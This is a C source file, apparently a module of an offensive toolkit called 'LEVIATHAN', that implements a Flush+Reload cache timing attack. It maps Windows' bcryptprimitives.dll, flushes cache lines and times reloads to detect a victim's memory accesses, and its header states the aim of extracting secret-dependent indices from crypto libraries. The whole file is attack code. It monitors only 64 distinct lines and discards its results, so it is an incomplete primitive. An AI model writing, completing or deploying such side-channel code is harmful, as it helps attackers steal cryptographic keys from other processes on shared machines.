/*
 * LEVIATHAN — FLUSH+RELOAD CACHE ATTACK
 * Targets memory shared with the victim (shared DLL page or file mmap).
 * Flush the line, wait for victim to (maybe) access it, then time our
 * own reload: a fast reload means the victim accessed that line.
 *
 * Used to extract secret-dependent table indices from crypto libraries.
 */

#include "../include/advanced.h"

#include <intrin.h>
#include <string.h>

#define LV_FR_SLOTS     256
#define LV_FR_PAGE      4096
#define LV_FR_HIT       80     /* cycles  */
#define LV_FR_SAMPLES   4096
#define LV_TARGET_LIB   "C:\\Windows\\System32\\bcryptprimitives.dll"

static u64 rdtsc_fenced(void) {
    _mm_lfence();
    u64 t = __rdtsc();
    _mm_lfence();
    return t;
}

static u32 probe_line(void *addr) {
    u64 t0 = rdtsc_fenced();
    volatile u8 v = *(volatile u8 *)addr;
    u64 t1 = rdtsc_fenced();
    (void)v;
    return (u32)(t1 - t0);
}

void ad_flush_reload(void) {
    /* Map a known-victim shared module so cache lines are coherent across us and victim.
     * If file mappings are unavailable, fall back to in-process target. */
    HMODULE h = LoadLibraryA(LV_TARGET_LIB);
    u8 *shared = h ? (u8 *)h : NULL;
    if (!shared) {
        shared = (u8 *)VirtualAlloc(NULL, LV_FR_SLOTS * LV_FR_PAGE,
                                     MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        if (!shared) return;
        memset(shared, 0x66, LV_FR_SLOTS * LV_FR_PAGE);
    }

    /* Pick a set of cache lines to monitor (offsets within the shared mapping). */
    static u32 offsets[LV_FR_SLOTS];
    for (u32 i = 0; i < LV_FR_SLOTS; i++) {
        offsets[i] = (i * 64) & (LV_FR_PAGE - 1);
    }

    static u8 hits[LV_FR_SLOTS * (LV_FR_SAMPLES / LV_FR_SLOTS)];
    u32 h_idx = 0;

    for (u32 sample = 0; sample < LV_FR_SAMPLES; sample++) {
        u32 slot = sample % LV_FR_SLOTS;
        u8 *line = shared + offsets[slot];
        _mm_clflush(line);
        _mm_mfence();

        /* Wait briefly — let the victim possibly access the line */
        for (volatile u32 i = 0; i < 512; i++) ;

        u32 dt = probe_line(line);
        if (dt < LV_FR_HIT) {
            if (h_idx < sizeof(hits)) hits[h_idx++] = 1;
        } else {
            if (h_idx < sizeof(hits)) hits[h_idx++] = 0;
        }
    }
    (void)hits;

    if (!h) VirtualFree(shared, 0, MEM_RELEASE);
}
